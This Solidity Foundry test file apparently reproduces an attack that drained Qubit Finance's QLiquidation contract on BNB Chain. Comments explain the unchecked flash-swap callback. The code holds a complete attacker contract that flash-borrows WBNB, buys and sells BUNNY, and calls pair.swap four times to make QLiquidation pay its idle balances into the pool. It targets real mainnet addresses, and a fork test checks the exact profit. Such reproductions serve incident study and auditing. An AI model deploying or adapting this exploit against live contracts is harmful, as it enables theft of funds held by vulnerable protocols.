// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// @KeyInfo - Total Lost : ~2633.7 USD (Qubit QLiquidation drained of idle USDC/BUSD/ETH/WBNB; attacker profit ~5.04664 BNB / ~2320.81 USD)
// Attacker : https://bscscan.com/address/0x04a38b7cac206fb8dc4a0c504e1e136dc8a31a51
// Attack Contract : https://bscscan.com/address/0x5013261719846ff47a51a3e5f80b50863f0c1a18
// Vulnerable Contract : https://bscscan.com/address/0x2407b922137014342481dbcb1e25252ad21f3d85 (Qubit Finance QLiquidation proxy)
// Victim : https://bscscan.com/address/0x2407b922137014342481dbcb1e25252ad21f3d85 (QLiquidation's own idle USDC/BUSD/ETH/WBNB balance)
// Attack Tx : https://bscscan.com/tx/0xd3abe4c68ff3ba1bae2a068480057b02b7b85084b0f7a9a9312d142e37a68b33 (block 142199733, index 2)

// @Analysis
// QLiquidation.pancakeCall only checks msg.sender == BUNNY_BNB (or CAKE_BNB) pair; it ignores the `sender`
// parameter and never verifies that it was itself the account that initiated the Pancake flash-swap. Any
// caller can therefore call pair.swap(amount0Out, amount1Out, to = QLiquidation, data) directly, and the
// pair will invoke QLiquidation.pancakeCall(caller, amount0Out, amount1Out, data) on its behalf.
// 1. Flash-loan WBNB from the BUNNY/WBNB PancakeV3 pool.
// 2. Buy BUNNY on the BUNNY/WBNB V2 pair with the whole flashed amount.
// 3. Four times, call pair.swap(1 wei WBNB out, 0, to = QLiquidation, data) with data encoding
//    (qTokenBorrowed = qBNB, qTokenCollateral in {qUSDC, qBUSD, qETH, qBNB}, borrower, loanBalance, amount = 1).
//    Inside the callback QLiquidation "liquidates" 1 wei of real borrower debt, then unconditionally repays
//    loanBalance*10000/9975+1 of the *collateral token's* WBNB value to the pair out of its own idle balance
//    of USDC/BUSD/ETH/WBNB -- a balance built up from unrelated past liquidations, unrelated to the 1-wei
//    "debt" actually repaid. The pair only needed 1 wei of WBNB to balance the swap it was asked for, so the
//    rest is a pure donation into the pool.
// 4. Sell all the BUNNY back; because of the WBNB donated by QLiquidation in step 3 the pool now returns more
//    WBNB than was spent in step 2.
// 5. Repay the V3 flash loan and keep the surplus.
// Numbers (loanBalance per round, qToken/borrower addresses) are the exact values decoded from the on-chain
// tx's swap calldata; the swap itself is reconstructed on a fork with PancakeRouter/PancakePair/PancakeV3Pool
// calls, not replayed calldata.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPancakeV3Pool {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakePair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant BUNNY = IERC20(0xC9849E6fdB743d08fAeE3E34dd2D1bc69EA11a51);
IPancakeV3Pool constant V3_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849);
IPancakePair constant BUNNY_BNB = IPancakePair(0x5aFEf8567414F29f0f927A0F2787b188624c10E2);
IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant QLIQUIDATION = 0x2407B922137014342481dBCB1e25252Ad21F3d85;

address constant QBNB = 0x3A783ACe7fd7403584B89FB7979c536b22c2495C;
address constant QUSDC = 0xd274A1b63b96EF7a3e62A988E4Fed7beaa029F91;
address constant QBUSD = 0xEfB6200fF7Cb8C7db063677Bfdcc5644eCd0807c;
address constant QETH = 0x7d80D724574a1DE5D5dfCba4B0ABDB7940E9D619;
address constant BORROWER = 0xC67CFBA640a7580FeE1Eb047b15750c900AE1506;

contract QubitLiquidationAttacker {
    address immutable owner = msg.sender;

    uint256 constant FLASH_WBNB = 1_747_610_000_000_000_000_000;

    uint256[4] loanBalances = [
        4_689_991_343_604_316_454,
        456_621_196_963_820_916,
        374_613_542_169_345_486,
        168_936_044_132_462_629
    ];
    address[4] collaterals = [QUSDC, QBUSD, QETH, QBNB];

    function attack() external {
        address t0 = V3_POOL.token0();
        uint256 amount0 = t0 == address(WBNB) ? FLASH_WBNB : 0;
        uint256 amount1 = t0 == address(WBNB) ? 0 : FLASH_WBNB;
        V3_POOL.flash(address(this), amount0, amount1, "");

        WBNB.transfer(owner, WBNB.balanceOf(address(this)));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(V3_POOL));

        WBNB.approve(address(ROUTER), type(uint256).max);
        BUNNY.approve(address(ROUTER), type(uint256).max);

        address[] memory buyPath = new address[](2);
        (buyPath[0], buyPath[1]) = (address(WBNB), address(BUNNY));
        ROUTER.swapExactTokensForTokens(FLASH_WBNB, 0, buyPath, address(this), block.timestamp);

        for (uint256 i = 0; i < 4; i++) {
            bytes memory data = abi.encode(QBNB, collaterals[i], BORROWER, loanBalances[i], uint256(1));
            BUNNY_BNB.swap(1, 0, QLIQUIDATION, data);
        }

        address[] memory sellPath = new address[](2);
        (sellPath[0], sellPath[1]) = (address(BUNNY), address(WBNB));
        ROUTER.swapExactTokensForTokens(BUNNY.balanceOf(address(this)), 0, sellPath, address(this), block.timestamp);

        uint256 fee = fee0 > 0 ? fee0 : fee1;
        WBNB.transfer(address(V3_POOL), FLASH_WBNB + fee);
    }
}

contract QubitLiquidationExploit is Test {
    uint256 constant PROFIT_WBNB = 5_046_637_676_661_412_853; // on-chain transfer to the attacker EOA

    function setUp() public {
        vm.createSelectFork("bsc", 142_199_732);
        vm.roll(142_199_733);
        vm.warp(1_798_558_066);
    }

    function testExploit() public {
        uint256 before = WBNB.balanceOf(address(this));

        new QubitLiquidationAttacker().attack();

        uint256 profit = WBNB.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        assertEq(profit, PROFIT_WBNB, "WBNB profit equals the on-chain transfer");
    }
}
